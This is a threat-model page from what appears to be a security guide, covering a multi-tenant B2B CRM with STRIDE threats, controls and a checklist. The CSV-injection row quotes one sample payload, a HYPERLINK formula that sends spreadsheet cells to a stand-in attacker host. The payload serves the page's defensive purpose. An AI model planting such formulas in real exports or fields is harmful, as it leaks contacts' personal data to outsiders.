# Threat model: B2B CRM

A multi-tenant tool where companies store contacts, deals, notes and activity. Users import spreadsheets, export lists, connect integrations (email, calendar, Zapier-style automations) through API tokens, and larger customers sign in with SSO and provision users with SCIM.

## What's different about it

- **Assets:** each customer's contact and deal data (often personal data of people who never signed up), exports, API tokens per integration, SSO configuration, the audit trail customers ask for in security reviews.
- **Actors:** users inside a customer with different roles, a customer's former employees, integration services holding tokens, your own support staff, and other tenants.
- **Trust boundaries:** tenant ↔ tenant inside one database. User ↔ admin inside one tenant. Your app ↔ the customer's identity provider. Integrations ↔ your API. Your app → files the user opens in Excel.

## Extra threats

| STRIDE | Threat | Concrete scenario | Control | Where in this repo |
|---|---|---|---|---|
| I | Cross-tenant data leak | A new `activities` table ships without RLS, or a view runs as its owner, and customer A's search returns customer B's deals. | RLS enabled and forced on every table, views with `security_invoker`, catalog tests that fail when a new table breaks the rule, two-tenant isolation tests. | [15 §1–3, §9](../15-supabase.md), [`20261220000001_secure_multitenant.sql`](../../examples/supabase/supabase/migrations/20261220000001_secure_multitenant.sql), [`security.test.sql`](../../examples/supabase/supabase/tests/security.test.sql): *tenant A cannot read tenant B documents* |
| E | Privilege drift below RLS | A later migration creates a table or function, and the browser role gets access through a default grant nobody noticed. | Revoke default privileges for browser roles, grant per column, and a data-driven grants audit in CI. | [`20261221000001_grants_hardening.sql`](../../examples/supabase/supabase/migrations/20261221000001_grants_hardening.sql), grants audit tests in [`security.test.sql`](../../examples/supabase/supabase/tests/security.test.sql), [15 In this repo](../15-supabase.md#in-this-repo) |
| T | CSV and formula injection | An attacker sets their company name to `=HYPERLINK("https://evil.example/?"&A1:A50,"Click")`. A sales rep exports contacts and opens the file in Excel. | On export, prefix any cell starting with `=`, `+`, `-`, `@`, tab or carriage return with a single quote. On import, validate types and size, reject or quote formulas. Cap rows per import. | Not in this repo. |
| S | Offboarding gaps with SSO | A fired employee is removed from the customer's identity provider but keeps a 30-day session and a personal API token. | Short sessions, SCIM deprovisioning that revokes sessions **and** tokens, "sign out everywhere" for admins. Tokens belong to the integration, not the person, where possible. | `revokeAllSessions()` in [`session.ts`](../../examples/worker/src/session.ts) and `POST /api/admin/logout-all`, [04](../04-sessions-and-login.md), offboarding in [03](../03-accounts-and-2fa.md). SSO and SCIM: not in this repo. |
| E | Over-scoped API tokens | One token per workspace with full read and write. A leaked automation token exports every contact. | One token per integration, scoped (read-only contacts, write deals), stored only as a hash, shown once, with an expiry and a last-used date. | Hash-at-rest pattern: session and link tokens in [04](../04-sessions-and-login.md), [`session.ts`](../../examples/worker/src/session.ts). Scoped API tokens: not in this repo. |
| I | Bulk export as exfiltration | A user about to leave exports the whole customer list. | Exports need a role, go through CSRF and session checks, are written to the audit log, rate-limited, and over a threshold notify the workspace admin. | `POST /api/admin/export` in [`index.ts`](../../examples/worker/src/index.ts), test *requires a session and a valid CSRF token for state-changing actions*; [05](../05-csrf-and-headers.md). Admin notification: not in this repo. |
| R | No audit trail customers can trust | A customer's security review asks "who viewed or exported this record", and rows can be edited by anyone with database access. | Append-only, hash-chained audit log, verified on a schedule, head anchored outside the app. Offer customers an audit export. | [`audit-log.ts`](../../examples/worker/src/audit-log.ts), cron in `wrangler.toml`, alert `audit_chain_broken` in [`observability.ts`](../../examples/worker/src/observability.ts), [22 §2](../22-advanced-techniques.md) |
| I | Support staff access | Your support person can open any customer's data at any time, and the customer can't see that they did. | Staff access only with the customer's time-limited consent, logged in the customer-visible audit log. | Staff-only tables revoked from browser roles in [15 §3](../15-supabase.md). Consent-based support access: not in this repo. |

## Checklist

- [ ] RLS forced on every table; catalog and two-tenant tests in CI
- [ ] Default privileges revoked; grants audit passes
- [ ] Export escapes formula characters; import validates and caps rows
- [ ] SCIM or manual offboarding revokes sessions and tokens
- [ ] API tokens scoped per integration, hashed, expiring
- [ ] Exports need a role, are logged and rate-limited
- [ ] Hash-chained audit log, customer-visible where it matters
- [ ] Support access requires customer consent and is logged

---

[← Threat models](README.md) · [Threat model](../threat-model.md) · [Contents](../../README.md#contents)
